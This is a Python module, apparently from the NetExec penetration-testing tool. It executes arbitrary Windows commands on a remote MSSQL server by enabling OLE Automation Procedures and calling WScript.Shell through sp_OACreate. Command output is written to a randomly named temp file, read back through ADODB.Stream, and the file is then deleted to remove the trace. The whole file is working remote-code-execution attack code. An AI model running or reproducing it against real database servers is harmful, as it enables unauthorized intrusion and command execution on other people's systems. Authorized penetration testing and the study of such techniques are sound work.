from nxc.helpers.misc import gen_random_string


class OLEEXEC:
    def __init__(self, mssql):
        self.mssql = mssql
        self.mssql_conn = mssql.conn
        self.logger = mssql.logger
        self.output_path = None

    def run_query(self, query, error):
        self.logger.debug(f"Attempting to execute query: {query}")
        rows = self.mssql_conn.sql_query(query)
        if self.mssql_conn.lastError:
            self.logger.fail(f"{error}: {self.mssql_conn.lastError}")
        return rows

    def resolve_output_path(self):
        # GetSpecialFolder(2) is the SQL service account's own temp, where it can both write and delete
        raw = self.run_query("""
        DECLARE @fso INT, @folder INT, @path VARCHAR(8000);
        EXEC sp_OACreate 'Scripting.FileSystemObject', @fso OUT;
        EXEC sp_OAMethod @fso, 'GetSpecialFolder', @folder OUT, 2;
        EXEC sp_OAGetProperty @folder, 'Path', @path OUT;
        EXEC sp_OADestroy @folder;
        EXEC sp_OADestroy @fso;
        SELECT @path;
        """, "Error resolving temporary directory")

        if self.mssql_conn.lastError:
            return None

        temp_dir = "C:\\Windows\\Temp"
        if raw and raw[0]:
            val = next(iter(raw[0].values()))
            resolved = (val.decode("cp850") if isinstance(val, bytes) else str(val)).strip()
            if resolved:
                temp_dir = resolved
        return f"{temp_dir}\\{gen_random_string(8)}.log"

    def execute(self, command, get_output):
        output = ""

        self.mssql.backup_and_enable("advanced options")
        self.mssql.backup_and_enable("Ole Automation Procedures")

        try:
            self.output_path = self.resolve_output_path()
            if self.output_path is None:
                return None
            self.logger.debug(f"Command output path: {self.output_path}")
            escaped_command = command.replace("'", "''")
            escaped_output = self.output_path.replace("'", "''")

            self.run_query(f"""
            DECLARE @shell INT;
            EXEC sp_oacreate 'WScript.Shell', @shell OUT;
            EXEC sp_oamethod @shell, 'Run', NULL, 'cmd.exe /c "({escaped_command}) > "{escaped_output}" 2>&1"', 0, 1;
            EXEC sp_oadestroy @shell;
            """, "Error running command via OLE automation")
            if self.mssql_conn.lastError:
                return None

            if get_output:
                output = self.read_output(escaped_output)
        finally:
            self.cleanup()
            self.mssql.restore("Ole Automation Procedures")
            self.mssql.restore("advanced options")

        return output

    def read_output(self, escaped_output):
        # Read the file as raw bytes in the target's OEM codepage; decoding is left to mssql.clean_output (--codec)
        raw = self.run_query(f"""
        DECLARE @stream INT, @rc INT, @chunk VARBINARY(8000), @result VARBINARY(MAX);

        EXEC sp_OACreate 'ADODB.Stream', @stream OUT;
        EXEC sp_OASetProperty @stream, 'Type', 1;
        EXEC sp_OAMethod @stream, 'Open';
        EXEC @rc = sp_OAMethod @stream, 'LoadFromFile', NULL, '{escaped_output}';

        -- sp_OA output params top out at 8000 bytes, so read in blocks and accumulate
        IF @rc = 0
        BEGIN
            SET @result = 0x;
            EXEC sp_OASetProperty @stream, 'Position', 0;
            WHILE 1 = 1
            BEGIN
                SET @chunk = NULL;
                EXEC sp_OAMethod @stream, 'Read', @chunk OUT, 8000;
                IF @chunk IS NULL OR DATALENGTH(@chunk) = 0 BREAK;
                SET @result = @result + @chunk;
            END;
        END;

        EXEC sp_OAMethod @stream, 'Close';
        EXEC sp_OADestroy @stream;
        SELECT @result;
        """, "Error reading command output")

        if self.mssql_conn.lastError:
            return None

        self.logger.debug(f"Raw results from query: {raw}")
        if raw and raw[0]:
            val = next(iter(raw[0].values()))
            if val is not None:
                # impacket returns VARBINARY as a hex string; mssql.clean_output decodes the bytes with --codec
                return bytes.fromhex(val) if isinstance(val, str) else val
        return None

    def cleanup(self):
        if not self.output_path:
            return
        escaped_output = self.output_path.replace("'", "''")
        delete_query = f"""
        DECLARE @fso INT;
        EXEC sp_OACreate 'Scripting.FileSystemObject', @fso OUT;
        EXEC sp_OAMethod @fso, 'DeleteFile', NULL, '{escaped_output}';
        EXEC sp_OADestroy @fso;
        """
        self.logger.debug(f"Attempting to execute query: {delete_query}")
        self.mssql_conn.sql_query(delete_query)
        if self.mssql_conn.lastError:
            self.logger.fail(f"Error deleting '{self.output_path}', artifact may remain: {self.mssql_conn.lastError}")
